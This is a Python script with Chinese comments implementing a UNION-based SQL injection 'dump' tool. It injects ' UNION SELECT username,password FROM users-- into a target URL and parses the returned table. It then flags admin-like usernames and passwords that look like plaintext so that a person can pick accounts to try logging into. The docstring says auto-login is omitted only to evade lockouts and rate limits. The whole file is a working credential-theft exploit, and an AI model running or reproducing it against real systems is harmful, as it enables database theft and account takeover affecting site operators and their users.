# -*- coding: utf-8 -*-
"""UNION 拖库：一次请求把数据拉出来，标出可疑线索，由人挑几个试登录。

不做自动登录——避免触发账号锁定、验证码和频率限制。
"""

import re
from urllib.parse import quote

import requests
from bs4 import BeautifulSoup

# 用户名里出现这些词，标为可疑
HINT_ADMIN_WORDS = ("admin", "root", "manager", "sysadmin", "administrator", "管理")

# 长得像哈希的密码
HASH_RE = re.compile(r"^[0-9a-fA-F]{16,}$")


def parse_rows(html):
    """从 HTML 表格里提取 (第一列, 第二列)，跳过纯表头行。"""
    soup = BeautifulSoup(html, "html.parser")
    rows = []
    for tr in soup.find_all("tr"):
        if tr.find("th") and not tr.find("td"):
            continue
        cells = [c.get_text(strip=True) for c in tr.find_all(["td", "th"])]
        if len(cells) >= 2:
            rows.append((cells[0], cells[1]))
    return rows


def add_hints(rows):
    """给每行加提示：用户名可疑 / 密码过长 / 疑似明文。"""
    if not rows:
        return []

    lengths = [len(pwd) for _, pwd in rows]
    longest = sorted(lengths, reverse=True)[:3]

    result = []
    for user, pwd in rows:
        hints = []
        low = user.lower()
        if any(word in low for word in HINT_ADMIN_WORDS):
            hints.append("用户名可疑")
        if len(pwd) >= 8 and len(pwd) in longest:
            hints.append(f"密码长度 {len(pwd)}")
        if 6 <= len(pwd) < 20 and not HASH_RE.match(pwd):
            hints.append("疑似明文")
        result.append({"username": user, "password": pwd, "hints": hints})
    return result


def union_dump(
    url_template,
    table="users",
    fields="username,password",
    payload_template="' UNION SELECT {fields} FROM {table}--",
    timeout=10.0,
    proxy="",
    max_rows=200,
):
    """执行一次 UNION 拖库。

    ``url_template`` 里用 ``{payload}`` 表示注入点，例如::

        http://target/filter?category=Gifts{payload}

    返回 ``(rows, error)``：``error`` 非空表示请求或解析失败。
    """
    payload = payload_template.replace("{fields}", fields).replace("{table}", table)
    url = url_template.replace("{payload}", quote(payload))

    proxies = {"http": proxy, "https": proxy} if proxy else {"http": None, "https": None}

    try:
        resp = requests.get(url, timeout=timeout, proxies=proxies)
    except requests.RequestException as exc:
        return [], f"请求失败：{exc}"

    rows = parse_rows(resp.text)
    if not rows:
        return [], "没从响应里解析出表格行，检查注入语法或页面结构"

    if len(rows) > max_rows:
        rows = rows[:max_rows]

    return add_hints(rows), ""
